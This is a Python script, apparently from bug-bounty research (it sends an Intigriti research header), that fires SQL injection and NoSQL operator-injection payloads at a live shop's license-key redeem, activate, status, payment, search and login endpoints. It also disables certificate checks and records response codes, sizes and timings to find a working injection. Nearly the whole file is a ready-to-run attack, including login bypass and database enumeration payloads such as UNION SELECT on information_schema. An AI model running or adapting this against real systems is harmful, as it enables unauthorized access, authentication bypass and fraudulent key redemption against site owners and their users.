#!/usr/bin/env python3
"""Quick raw response probe to understand server behavior."""
import requests, json, urllib3, time
urllib3.disable_warnings()

s = requests.Session()
s.headers.update({
    "X-Intigriti-Research": "Shadowdown",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
    "Content-Type": "application/json",
})
s.verify = False

tests = [
    # CDK endpoints
    ("key_redeem CLEAN",   "https://key.aigun.online/api/redeem",   {"code": "AAAA1111BBBB2222"}),
    ("key_redeem SQLI",    "https://key.aigun.online/api/redeem",   {"code": "' OR 1=1--"}),
    ("key_redeem NOSQL",   "https://key.aigun.online/api/redeem",   {"code": {"$ne": None}}),
    ("key_redeem EMPTY",   "https://key.aigun.online/api/redeem",   {"code": ""}),
    ("key_redeem NULL",    "https://key.aigun.online/api/redeem",   {"code": None}),
    ("key_redeem UNION",   "https://key.aigun.online/api/redeem",   {"code": "' UNION SELECT @@version,2,3--"}),
    ("key_json CLEAN",     "https://key.aigun.online/api/json",     {"code": "AAAA1111BBBB2222", "payload": "test"}),
    ("key_json SQLI",      "https://key.aigun.online/api/json",     {"code": "' OR 1=1--", "payload": "test"}),
    ("key_json NOSQL",     "https://key.aigun.online/api/json",     {"code": {"$ne": None}, "payload": {"$ne": None}}),
    ("key_status CLEAN",   "https://key.aigun.online/api/status",   {"code": "AAAA1111BBBB2222"}),
    ("key_status SQLI",    "https://key.aigun.online/api/status",   {"code": "' UNION SELECT table_name FROM information_schema.tables--"}),
    ("key_activate CLEAN", "https://key.aigun.online/api/activate", {"code": "AAAA1111BBBB2222"}),
    ("key_activate SQLI",  "https://key.aigun.online/api/activate", {"code": "'; SELECT @@version;--"}),
    # Item endpoints
    ("valuation CLEAN",    "https://aigun.online/user/api/index/valuation", {"itemId": "5", "quantity": 1}),
    ("valuation SQLI",     "https://aigun.online/user/api/index/valuation", {"itemId": "5' OR 1=1--"}),
    ("valuation NOSQL",    "https://aigun.online/user/api/index/valuation", {"itemId": {"$ne": None}}),
    ("stock CLEAN",        "https://aigun.online/user/api/index/stock", {"itemId": "5", "quantity": 1}),
    ("stock SQLI",         "https://aigun.online/user/api/index/stock", {"itemId": "5' OR 1=1--"}),
    ("pay CLEAN",          "https://aigun.online/user/api/index/pay?itemId=5", {}),
    ("pay SQLI",           "https://aigun.online/user/api/index/pay?itemId=5' OR 1=1--", {}),
    ("commodity CLEAN",    "https://aigun.online/user/api/index/commodity", {"keywords": "test", "limit": 10, "page": 1}),
    ("commodity SQLI",     "https://aigun.online/user/api/index/commodity", {"keywords": "' OR 1=1--", "limit": 10, "page": 1}),
    ("commodity UNION",    "https://aigun.online/user/api/index/commodity", {"keywords": "' UNION SELECT @@version,2,3--", "limit": 10, "page": 1}),
    ("query CLEAN",        "https://aigun.online/user/api/index/query", {"keywords": "test", "page": 1, "limit": 10}),
    ("query SQLI",         "https://aigun.online/user/api/index/query", {"keywords": "' OR 1=1--", "page": 1, "limit": 10}),
    ("login CLEAN",        "https://aigun.online/user/api/authentication/login", {"username": "test", "password": "test123"}),
    ("login SQLI",         "https://aigun.online/user/api/authentication/login", {"username": "' OR 1=1--", "password": "x"}),
    ("login NOSQL",        "https://aigun.online/user/api/authentication/login", {"username": {"$ne": None}, "password": {"$ne": None}}),
    # Extra params on key endpoints
    ("redeem ARRAY",       "https://key.aigun.online/api/redeem",   {"code": ["test", "' OR 1=1--"]}),
    ("redeem INT",         "https://key.aigun.online/api/redeem",   {"code": 12345}),
    ("redeem BOOL",        "https://key.aigun.online/api/redeem",   {"code": True}),
    # Try GET variants
    ("redeem GET",         "https://key.aigun.online/api/redeem?code=' OR 1=1--", "GET"),
    ("status GET",         "https://key.aigun.online/api/status?code=' OR 1=1--", "GET"),
]

results = []
for entry in tests:
    name = entry[0]
    url = entry[1]
    if len(entry) == 3 and entry[2] == "GET":
        method = "GET"
        body = None
    else:
        method = "POST"
        body = entry[2]
    
    try:
        t0 = time.time()
        if method == "POST":
            r = s.post(url, json=body, timeout=12)
        else:
            r = s.get(url, timeout=12)
        elapsed = time.time() - t0
        
        result = {
            "name": name,
            "status": r.status_code,
            "time_ms": round(elapsed * 1000),
            "len": len(r.text),
            "body": r.text[:800],
            "ct": r.headers.get("content-type", ""),
        }
        results.append(result)
        print(f"[{r.status_code}] {round(elapsed*1000):>5}ms {len(r.text):>6}b  {name}")
        print(f"     CT: {r.headers.get('content-type','?')}")
        print(f"     Body: {r.text[:400]}")
        print()
    except Exception as e:
        print(f"[ERR]                {name}: {e}")
        print()

# Save full dump
with open("aigun-inject-results/raw_probe.json", "w") as f:
    json.dump(results, f, indent=2)

print(f"\nTotal: {len(results)} responses saved to aigun-inject-results/raw_probe.json")

# Quick analysis
statuses = {}
sizes = {}
for r in results:
    statuses[r["status"]] = statuses.get(r["status"], 0) + 1
    k = r["name"].split()[0]
    if k not in sizes:
        sizes[k] = []
    sizes[k].append(r["len"])

print(f"\nStatus distribution: {statuses}")
print(f"\nResponse size by endpoint prefix:")
for k, v in sizes.items():
    print(f"  {k}: sizes={v}")
